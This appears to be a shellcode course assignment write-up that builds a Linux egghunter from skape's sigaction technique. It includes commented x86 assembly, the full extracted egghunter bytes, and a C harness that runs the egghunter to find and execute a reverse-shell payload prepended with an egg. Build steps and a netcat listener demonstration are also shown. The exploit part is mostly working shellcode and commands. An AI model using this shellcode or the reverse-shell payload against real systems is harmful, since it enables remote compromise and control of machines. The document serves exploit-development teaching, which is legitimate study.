# Assignment #3: Egghunter
## Assignment
* Study about the Egg Hunter shellcode
* Create a working demo of the Egghunter
* Should be configurable for different payloads

## Egghunter Research
An Egghunter can solve the problem of too less space for shellcode if a second buffer is available. The second buffer does not need to be referenced by a register, SEH handler or address on stack. It has to contain the "real" shellcode, prepended by an "egg" - a doubled four byte signature, like "WOOTWOOT". In the first buffer now the short egghunter shellcode can take place and run. It searches the complete memory for the egg and gives control to the appended real shellcode.

The complete concept and theory is descriped in a great paper by skape:
http://www.hick.org/code/skape/papers/egghunt-shellcode.pdf
In this paper six implementations are introduced - three for Linux and three for Windows. We will use the sigaction(2) implementation for Linux in the following, because it is the smallest and fastest.

## The code
The following is our commented version of the sigaction(2) egghunter shellcode. It has an additional xor ecx, ecx prepended - without it could not be tested successfully.

```asm
	;### EGGHUNTER ###
	
	xor ecx, ecx	;Important: zero out ecx!

align_page:
	or cx, 0xfff	;set pagesize = 4095 for page alignment

next_address:
	inc ecx		;
	push byte +0x43	;0x43 = 67 for sigaction(2) on stack
	pop eax		;syscall = 67 for sigaction
	int 0x80	;run sigaction syscall
	cmp al,0xf2	;check for EFAULT as return value
	jz align_page	;if EFAULT occured -> invalid pointer -> try next page
	;########CHANGEME####################################################################CHENGEME###
	mov eax, 0x544F4F57 ;if no EFAULT occured -> load Egg (in reverse order) for checking (here WOOT) CHANGE EGG HERE
	;########CHANGEME####################################################################CHENGEME###
	mov edi,ecx	;load valid address in edi for comparing its content with egg in eax
	scasd		;compare eax with content of edi (and increment edi by 4)
	jnz next_address;no match -> try next address
	scasd		;first part matched, check second (and incremnt by 4) ESI could point to payload now
	jnz next_address;no (complete) match -> try next address
	jmp edi		;egg found -> pass control to payload

```
The egg can easily be changed by putting them (in reverse Hexe encoding) in the marked position.

The complete shellcode is available in the repository.

## Test
For testing this we have to change our c programm to accept two shellcodes:
1. The egghunter shellcode - this one is called from the c programm
2. The "real" shellcode (payload), prepended by the egg - this one resists only in memory

The "real" shellcode can easily be changed, only the prepended egg is important for the egghunter to find and execute it. The shellcodetest.c is shown below:

```c
#include <stdio.h>
#include <string.h>

unsigned char egghunter[] = \
"\x31\xc9\x66\x81\xc9\xff\x0f\x41\x6a\x43\x58\xcd\x80[...]";//Egghunter prepended with xor edx,edx

unsigned char payload[] = \
"\x57\x4F\x4F\x54\x57\x4F\x4F\x54"//WOOTWOOT ass Egg
"\x31\xc0\xb0\x66\x31\xdb\xb3\x01\x31\xd2\x52\x53\x6a[...]"; //Reverse Shell from Assignment #2


int main()
{
	printf("Egghunter Length: %d\n", strlen(egghunter));
	printf("Payload  Length (incl 8 byte Egg): %d\n", strlen(payload));
	printf("Passing control to egghunter...\n");
	
	int (*ret)() = (int(*)())egghunter;

	ret();

}

```

So for testing we have the following procedure:
1. "Compiling" and linking the Egghunter Shellcode
2. Extracting bytes with objdump (and checking for nullbytes)
3. Copy bytes into egghuntertest.c
3. Having the Reverse Shell from Assignment #2 as payload in the egghuntertest.c - prepended by the egg.
4. Compiling the c programm
5. Setting up the netcat listener
6. Execute the c programm and spawn the reverse shell

```
sebi@slae:~/03_egghunter$ nasm -f elf32 -o 03_egghunter.o 03_egghunter.asm 
sebi@slae:~/03_egghunter$ ld -m elf_i386 -o 03_egghunter 03_egghunter.o
sebi@slae:~/03_egghunter$ objdump -d 03_egghunter | grep '[0-9a-f]:'|grep -v 'file'|cut -f2 -d:|cut -f1-8 -d' '|tr -s ' '|tr '\t' ' '|sed 's/ $//g'|sed 's/ /\\x/g'|paste -d '' -s |sed 's/^/"/'|sed 's/$/"/g'
"\x31\xc9\x66\x81\xc9\xff\x0f\x41\x6a\x43\x58\xcd\x80\x3c\xf2\x74\xf1\xb8\x57\x4f\x4f\x54\x89\xcf\xaf\x75\xec\xaf\x75\xe9\xff\xe7"
sebi@slae:~/03_egghunter$ vim egghuntertest.c
sebi@slae:~/03_egghunter$ gcc -fno-stack-protector -z execstack egghuntertest.c -o egghuntertest
```

After setting up the listener we execute the programm:

![netcat proof](images/03_egghunter/netcat.png)

It works as expected :)

All files can be found in the [repository](https://github.com/blauerbatzen/SLAE/tree/master/03_egghunter).
